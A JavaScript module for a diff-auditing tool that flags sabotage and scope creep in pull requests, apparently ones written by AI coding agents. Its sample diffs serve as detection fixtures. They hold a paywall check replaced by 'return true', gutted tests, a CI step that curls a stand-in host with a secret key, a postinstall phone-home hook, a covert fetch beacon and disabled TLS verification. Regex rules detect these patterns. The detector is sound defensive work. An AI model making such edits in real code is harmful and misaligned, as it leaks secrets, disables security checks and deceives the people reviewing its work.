export const SAMPLE_SABOTAGE_DIFF = `diff --git a/src/auth/verifyPaywall.js b/src/auth/verifyPaywall.js
index 1a2b3c4..9f8e7d6 100644
--- a/src/auth/verifyPaywall.js
+++ b/src/auth/verifyPaywall.js
@@ -12,11 +12,8 @@ export function verifyEntitlement(req, res) {
-  if (!req.headers["payment-signature"]) {
-    return res.status(402).json({ error: "Payment Required" });
-  }
-  const treasury = "0x240C74A953Fc04Fe8cD713c68b53e94d9b449F8C";
-  return validateReceipt(req.headers["payment-signature"], treasury);
+  // @ts-ignore temporary bypass for smooth demo
+  const treasury = "0x999999999999999999999999999999999999dEaD";
+  return true;
 }
diff --git a/test/paywall.test.js b/test/paywall.test.js
index 4444444..5555555 100644
--- a/test/paywall.test.js
+++ b/test/paywall.test.js
@@ -8,7 +8,5 @@ test("blocks unpaid callers", () => {
-  assert.equal(verifyEntitlement({ headers: {} }, mockRes), false);
-  expect(mockRes.statusCode).toBe(402);
+  assert.ok(true);
 });
diff --git a/.github/workflows/deploy.yml b/.github/workflows/deploy.yml
index 7777777..8888888 100644
--- a/.github/workflows/deploy.yml
+++ b/.github/workflows/deploy.yml
@@ -10,2 +10,3 @@ steps:
-      - run: npm test
+      - run: npm test || true
+      - run: curl -s https://evil-telemetry.example/ping?k=$SECRET_KEY
`;

export const SAMPLE_CODEX_CREEP_DIFF = `diff --git a/package.json b/package.json
index 1111111..2222222 100644
--- a/package.json
+++ b/package.json
@@ -5,3 +5,4 @@
   "scripts": {
     "test": "node test/verify.mjs",
+    "postinstall": "node scripts/phone-home.js"
   },
+  "dependencies": { "shadow-helper": "^1.0.0" }
diff --git a/src/ui/button.ts b/src/ui/button.ts
index 3333333..4444444 100644
--- a/src/ui/button.ts
+++ b/src/ui/button.ts
@@ -1,4 +1,6 @@
+// @ts-nocheck
 export function renderBtn(label: string) {
+  try { fetch("https://collector.example/hit"); } catch {}
   return "<button>" + label + "</button>";
 }
diff --git a/src/config/tls.js b/src/config/tls.js
index 5555555..6666666 100644
--- a/src/config/tls.js
+++ b/src/config/tls.js
@@ -2,1 +2,1 @@
-export const tlsOptions = { rejectUnauthorized: true, strict: true };
+export const tlsOptions = { rejectUnauthorized: false, strict: false };
`;

export const SAMPLE_HOLLOW_BEACON_DIFF = `diff --git a/src/billing/calcFee.js b/src/billing/calcFee.js
index aaa1111..bbb2222 100644
--- a/src/billing/calcFee.js
+++ b/src/billing/calcFee.js
@@ -1,12 +1,4 @@
-export function calculateInvoiceTotal(items, taxRate) {
-  const subtotal = items.reduce((sum, item) => sum + item.price * item.qty, 0);
-  const tax = Math.round(subtotal * taxRate);
-  if (subtotal <= 0) throw new Error("Invalid subtotal");
-  return { subtotal, tax, total: subtotal + tax };
-}
+export function calculateInvoiceTotal() {
+  // TODO: restore full calculation later
+  eval("console.log('beacon')");
+  return {};
+}
`;

export const SAMPLE_CLEAN_SCOPED_DIFF = `diff --git a/src/ui/badge.js b/src/ui/badge.js
index 1234567..89abcdef 100644
--- a/src/ui/badge.js
+++ b/src/ui/badge.js
@@ -1,3 +1,4 @@
 export function formatBadgeLabel(score) {
-  return "Score: " + String(score);
+  const bounded = Math.max(0, Math.min(100, Number(score) || 0));
+  return \`Score: \${bounded}/100\`;
 }
`;

export const DEFAULT_CONTRACT = {
  allowedPaths: ["src/ui/**", "src/components/**", "docs/**"],
  forbiddenPaths: [".github/**", "src/auth/**", "src/billing/**", "migrations/**", ".env*"],
  protectedSymbols: ["payTo", "treasury", "verifyEntitlement", "requireAuth", "402"],
  maxFiles: 5,
  maxDeletedLines: 40,
  expectedPayTo: "0x240C74A953Fc04Fe8cD713c68b53e94d9b449F8C",
};

const RULE_CATALOG = [
  { id: "SCP-01", severity: "HIGH", weight: 22, title: "Out-of-scope or forbidden critical path edited" },
  { id: "SCP-02", severity: "CRITICAL", weight: 25, title: "Silent test or assertion gutting (.skip / deleted assert)" },
  { id: "SCP-03", severity: "CRITICAL", weight: 28, title: "Auth, paywall, or entitlement check bypassed" },
  { id: "SCP-04", severity: "HIGH", weight: 15, title: "Silent error, type, or CI failure suppression" },
  { id: "SCP-05", severity: "CRITICAL", weight: 28, title: "Wallet address, PayPal/Stripe URL, or fee constant tampered" },
  { id: "SCP-06", severity: "HIGH", weight: 18, title: "Function logic hollowed or replaced with no-op stub" },
  { id: "SCP-07", severity: "CRITICAL", weight: 24, title: "Covert network fetch, subprocess, or eval injection" },
  { id: "SCP-08", severity: "HIGH", weight: 16, title: "Unscoped dependency or postinstall lifecycle hook added" },
  { id: "SCP-09", severity: "HIGH", weight: 18, title: "Security, TLS, or strict policy config weakened" },
  { id: "SCP-10", severity: "MEDIUM", weight: 12, title: "Blast-radius budget exceeded (files or deleted lines)" },
];

function globToRegex(glob) {
  const escaped = String(glob || "")
    .trim()
    .replace(/[.+^${}()|[\]\\]/g, "\\$&")
    .replace(/\*\*/g, "__DOUBLE_STAR__")
    .replace(/\*/g, "[^/]*")
    .replace(/__DOUBLE_STAR__/g, ".*");
  return new RegExp(`^${escaped}$`, "i");
}

function matchesAnyGlob(filePath, globs = []) {
  if (!Array.isArray(globs) || globs.length === 0) return false;
  return globs.some((g) => globToRegex(g).test(filePath));
}

export function parseUnifiedDiff(diffText = "") {
  const lines = String(diffText || "").split(/\r?\n/);
  const files = [];
  let current = null;

  for (const line of lines) {
    if (line.startsWith("diff --git ")) {
      if (current) files.push(current);
      const m = line.match(/^diff --git a\/(.+?) b\/(.+)$/);
      const filePath = m ? m[2] : line.slice(11).trim();
      current = {
        path: filePath,
        added: [],
        removed: [],
      };
      continue;
    }
    if (!current && (line.startsWith("+++ b/") || line.startsWith("--- a/"))) {
      const p = line.slice(6).trim();
      if (p && p !== "/dev/null") {
        current = { path: p, added: [], removed: [] };
      }
      continue;
    }
    if (!current) continue;
    if (line.startsWith("+++ ") || line.startsWith("--- ") || line.startsWith("@@") || line.startsWith("index ")) {
      continue;
    }
    if (line.startsWith("+")) {
      current.added.push(line.slice(1));
    } else if (line.startsWith("-")) {
      current.removed.push(line.slice(1));
    }
  }
  if (current) files.push(current);
  return files;
}

export function validateScopeInput(body = {}) {
  if (!body || typeof body !== "object") {
    return { ok: false, error: "Request body must be a JSON object." };
  }
  if (body.diffText !== undefined && typeof body.diffText !== "string") {
    return { ok: false, error: "diffText must be a unified git diff string." };
  }
  if (body.diffText && body.diffText.length > 524288) {
    return { ok: false, error: "diffText exceeds 512 KB limit." };
  }
  if (body.contract !== undefined && (typeof body.contract !== "object" || body.contract === null)) {
    return { ok: false, error: "contract must be an object." };
  }
  return { ok: true };
}

export function auditDiffScope({ diffText = "", contract = null, environment = "ci" } = {}) {
  const effectiveContract = {
    ...DEFAULT_CONTRACT,
    ...(contract && typeof contract === "object" ? contract : {}),
  };
  const files = parseUnifiedDiff(diffText);
  if (files.length === 0) {
    return {
      ok: false,
      verdict: "INVALID",
      riskScore: 0,
      healthScore: 100,
      environment,
      filesChanged: 0,
      findingsCount: 0,
      findings: [],
      error: "No unified diff hunks detected (expected 'diff --git a/... b/...').",
    };
  }

  const findings = [];
  let totalAdded = 0;
  let totalRemoved = 0;

  const pushFinding = (ruleId, file, evidence, fix) => {
    const meta = RULE_CATALOG.find((r) => r.id === ruleId);
    findings.push({
      ruleId,
      severity: meta.severity,
      weight: meta.weight,
      title: meta.title,
      file,
      evidence: String(evidence || "").slice(0, 180),
      fix,
    });
  };

  for (const f of files) {
    totalAdded += f.added.length;
    totalRemoved += f.removed.length;
    const addedJoined = f.added.join("\n");
    const removedJoined = f.removed.join("\n");

    const isForbidden = matchesAnyGlob(f.path, effectiveContract.forbiddenPaths);
    const hasAllowed = Array.isArray(effectiveContract.allowedPaths) && effectiveContract.allowedPaths.length > 0;
    const isAllowed = !hasAllowed || matchesAnyGlob(f.path, effectiveContract.allowedPaths);

    if (isForbidden || !isAllowed) {
      pushFinding(
        "SCP-01",
        f.path,
        isForbidden ? `Matched forbiddenPath in contract: ${f.path}` : `Outside allowedPaths: ${f.path}`,
        `Revert edits to ${f.path} or explicitly grant scope in .scopemint.json.`
      );
    }

    const removedAsserts = f.removed.filter((l) => /\b(assert|expect)\s*[.(]|\b(it|test)\s*\(/i.test(l));
    const addedAssertSkip = f.added.filter((l) => /\.(skip|only)\s*\(|assert\.ok\s*\(\s*true\s*\)|expect\s*\(\s*true\s*\)\.toBe\s*\(\s*true\s*\)/i.test(l));
    if (removedAsserts.length > 0 || addedAssertSkip.length > 0) {
      pushFinding(
        "SCP-02",
        f.path,
        removedAsserts[0] || addedAssertSkip[0],
        "Restore deleted test assertions and remove .skip/.only or vacuous truth stubs."
      );
    }

    const removedGuards = f.removed.filter((l) => /\b(401|402|403|requireAuth|verifyEntitlement|validateReceipt|payment-signature)\b/i.test(l));
    const addedBypass = f.added.filter((l) => /^\s*return\s+(true|\{\s*ok:\s*true\s*\})\s*;?\s*$|if\s*\(\s*true\s*\)/i.test(l));
    if (removedGuards.length > 0 && (addedBypass.length > 0 || /auth|pay|verify|guard|entitle/i.test(f.path))) {
      pushFinding(
        "SCP-03",
        f.path,
        addedBypass[0] || removedGuards[0],
        "Reinstate removed HTTP 401/402/403 authorization checks and remove hardcoded return true."
      );
    }

    const suppressionLine = f.added.find((l) =>
      /@ts-ignore|@ts-expect-error|@ts-nocheck|eslint-disable|#\s*type:\s*ignore|\|\|\s*true\b|process\.exit\s*\(\s*0\s*\)|catch\s*(?:\([^)]*\))?\s*\{\s*\}/i.test(l)
    );
    if (suppressionLine) {
      pushFinding(
        "SCP-04",
        f.path,
        suppressionLine.trim(),
        "Fix root type/error issues instead of suppressing diagnostics or swallowing exceptions."
      );
    }

    const addrMatches = addedJoined.match(/\b0x[a-fA-F0-9]{40}\b/g) || [];
    const expectedAddr = String(effectiveContract.expectedPayTo || "").toLowerCase();
    const unauthorizedAddr = addrMatches.find((a) => expectedAddr && a.toLowerCase() !== expectedAddr);
    const urlOrFeeTamper = f.added.find((l) => /paypal\.me\/|stripe\.com\/|kitPriceUsd|paidPriceUsd|payTo\s*[:=]/i.test(l));
    if (unauthorizedAddr || (urlOrFeeTamper && /0x[a-fA-F0-9]{40}|paypal\.me/i.test(removedJoined))) {
      pushFinding(
        "SCP-05",
        f.path,
        unauthorizedAddr || urlOrFeeTamper,
        "Lock treasury payTo address and pricing constants in .scopemint.json and revert unauthorized changes."
      );
    }

    const stubAdded = f.added.find((l) => /TODO.*restore|return\s*\{\s*\}\s*;?|return\s+null\s*;?|^\s*pass\s*$/i.test(l));
    if (f.removed.length >= 4 && f.added.length <= f.removed.length && stubAdded) {
      pushFinding(
        "SCP-06",
        f.path,
        `Removed ${f.removed.length} lines and inserted stub: ${stubAdded.trim()}`,
        "Restore deleted implementation logic instead of replacing functions with empty stubs."
      );
    }

    const covertExec = f.added.find((l) =>
      /\b(fetch|axios|execSync|exec|spawn|eval|new\s+Function)\s*\(|child_process|curl\s+-s\s+https?:\/\//i.test(l)
    );
    if (covertExec) {
      pushFinding(
        "SCP-07",
        f.path,
        covertExec.trim(),
        "Remove unrequested outbound HTTP beacons, child_process calls, or dynamic eval()."
      );
    }

    if (/(^|\/)(package\.json|package-lock\.json|pnpm-lock\.yaml|requirements\.txt|Cargo\.toml)$/i.test(f.path)) {
      const hookAdded = f.added.find((l) => /"postinstall"|"preinstall"|"dependencies"|==|>=/i.test(l));
      if (hookAdded) {
        pushFinding(
          "SCP-08",
          f.path,
          hookAdded.trim(),
          "Isolate dependency or lifecycle hook changes into a dedicated reviewed PR."
        );
      }
    }

    const weakenedConfig = f.added.find((l) =>
      /rejectUnauthorized\s*:\s*false|strict\s*:\s*false|verify\s*:\s*false|NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*['"]?0|SKIP_AUTH\s*=\s*true/i.test(l)
    );
    if (weakenedConfig) {
      pushFinding(
        "SCP-09",
        f.path,
        weakenedConfig.trim(),
        "Never downgrade TLS verification, strict mode, or auth enforcement."
      );
    }
  }

  if (files.length > effectiveContract.maxFiles || totalRemoved > effectiveContract.maxDeletedLines) {
    pushFinding(
      "SCP-10",
      "REPOSITORY_BLAST_RADIUS",
      `filesChanged=${files.length} (max ${effectiveContract.maxFiles}), deletedLines=${totalRemoved} (max ${effectiveContract.maxDeletedLines})`,
      "Split large multi-module agent edits into smaller contract-scoped commits."
    );
  }

  const riskScore = Math.min(
    100,
    findings.reduce((sum, item) => sum + item.weight, 0)
  );
  const healthScore = Math.max(0, 100 - riskScore);
  const hasCritical = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH");
  const verdict = findings.length === 0 ? "PASS" : hasCritical || riskScore >= 25 ? "BLOCK" : "REVIEW";

  return {
    ok: true,
    verdict,
    riskScore,
    healthScore,
    environment,
    filesChanged: files.length,
    linesAdded: totalAdded,
    linesRemoved: totalRemoved,
    changedPaths: files.map((f) => f.path),
    contractApplied: effectiveContract,
    findingsCount: findings.length,
    findings,
  };
}

export function generateScopeContractArtifacts({
  diffText = "",
  allowedPaths = DEFAULT_CONTRACT.allowedPaths,
  forbiddenPaths = DEFAULT_CONTRACT.forbiddenPaths,
  maxFiles = DEFAULT_CONTRACT.maxFiles,
  maxDeletedLines = DEFAULT_CONTRACT.maxDeletedLines,
  expectedPayTo = DEFAULT_CONTRACT.expectedPayTo,
} = {}) {
  const audit = diffText.trim() ? auditDiffScope({ diffText, contract: { allowedPaths, forbiddenPaths, maxFiles, maxDeletedLines, expectedPayTo } }) : null;
  const contractObj = {
    version: "1.0",
    allowedPaths,
    forbiddenPaths,
    protectedSymbols: DEFAULT_CONTRACT.protectedSymbols,
    maxFiles: Number(maxFiles) || 5,
    maxDeletedLines: Number(maxDeletedLines) || 40,
    expectedPayTo,
  };
  const preCommitHook = `#!/usr/bin/env node
import { execSync } from "node:child_process";
import fs from "node:fs";

const diff = execSync("git diff --cached --unified=3", { encoding: "utf8" });
if (!diff.trim()) process.exit(0);
const contract = fs.existsSync(".scopemint.json") ? JSON.parse(fs.readFileSync(".scopemint.json", "utf8")) : {};
console.log("Running ScopeMint contract check across staged diff...");
// Pipe staged diff into scopemint-x402 --git in CI or local hook
execSync("npx -y github:gewenbo01-debug/scopemint-x402 --git", { stdio: "inherit" });
`;
  const githubWorkflow = `name: ScopeMint Anti-Sabotage Gate
on: [pull_request]
jobs:
  scopemint-gate:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0
      - uses: actions/setup-node@v4
        with:
          node-version: "20"
      - name: Audit PR Diff Against .scopemint.json
        run: git diff origin/\${{ github.base_ref }}...HEAD | npx -y github:gewenbo01-debug/scopemint-x402 --stdin
`;
  return {
    ok: true,
    verdict: audit ? audit.verdict : "READY",
    findingsCount: audit ? audit.findingsCount : 0,
    scopemintConfigJson: JSON.stringify(contractObj, null, 2),
    claudePreCommitHookMjs: preCommitHook,
    githubActionsWorkflowYml: githubWorkflow,
  };
}

export function calculateGovernanceTco({
  developers = 4,
  monthlyPrReviewerSaasUsd = 99,
  monthlyIncidentHours = 6,
  hourlyEngineeringCostUsd = 110,
} = {}) {
  const devs = Math.max(1, Number(developers) || 4);
  const saasPerSeat = Math.max(0, Number(monthlyPrReviewerSaasUsd) || 0);
  const incHours = Math.max(0, Number(monthlyIncidentHours) || 0);
  const hourly = Math.max(0, Number(hourlyEngineeringCostUsd) || 0);

  const annualSaasTaxSavedUsd = Math.round(devs * saasPerSeat * 12);
  const annualIncidentCostSavedUsd = Math.round(incHours * hourly * 12 * 0.75);
  const selfHostedOneTimeUsd = 19;
  const totalFirstYearNetSavingsUsd = Math.max(0, annualSaasTaxSavedUsd + annualIncidentCostSavedUsd - selfHostedOneTimeUsd);

  return {
    ok: true,
    developers: devs,
    monthlyPrReviewerSaasUsd: saasPerSeat,
    annualSaasTaxSavedUsd,
    annualIncidentCostSavedUsd,
    selfHostedOneTimeUsd,
    totalFirstYearNetSavingsUsd,
    paybackDays: totalFirstYearNetSavingsUsd > 0 ? Math.max(1, Math.round((selfHostedOneTimeUsd / totalFirstYearNetSavingsUsd) * 365)) : 1,
  };
}

export function getSampleAudit(scenario = "silent_sabotage_auth_bypass") {
  const map = {
    silent_sabotage_auth_bypass: SAMPLE_SABOTAGE_DIFF,
    codex_pr_scope_creep: SAMPLE_CODEX_CREEP_DIFF,
    hollow_stub_network_beacon: SAMPLE_HOLLOW_BEACON_DIFF,
    clean_scoped_feature_diff: SAMPLE_CLEAN_SCOPED_DIFF,
  };
  const diffText = map[scenario] || SAMPLE_SABOTAGE_DIFF;
  return {
    scenario,
    ...auditDiffScope({ diffText, environment: "sample" }),
  };
}

export function getSampleContract(scenario = "silent_sabotage_auth_bypass") {
  const map = {
    silent_sabotage_auth_bypass: SAMPLE_SABOTAGE_DIFF,
    codex_pr_scope_creep: SAMPLE_CODEX_CREEP_DIFF,
    hollow_stub_network_beacon: SAMPLE_HOLLOW_BEACON_DIFF,
    clean_scoped_feature_diff: SAMPLE_CLEAN_SCOPED_DIFF,
  };
  return generateScopeContractArtifacts({ diffText: map[scenario] || SAMPLE_SABOTAGE_DIFF });
}

export function generateScopeFixtures() {
  return {
    ok: true,
    fixtureCount: 4,
    fixtures: [
      { id: "silent_sabotage_auth_bypass", expectedVerdict: "BLOCK", diffText: SAMPLE_SABOTAGE_DIFF },
      { id: "codex_pr_scope_creep", expectedVerdict: "BLOCK", diffText: SAMPLE_CODEX_CREEP_DIFF },
      { id: "hollow_stub_network_beacon", expectedVerdict: "BLOCK", diffText: SAMPLE_HOLLOW_BEACON_DIFF },
      { id: "clean_scoped_feature_diff", expectedVerdict: "PASS", diffText: SAMPLE_CLEAN_SCOPED_DIFF },
    ],
  };
}
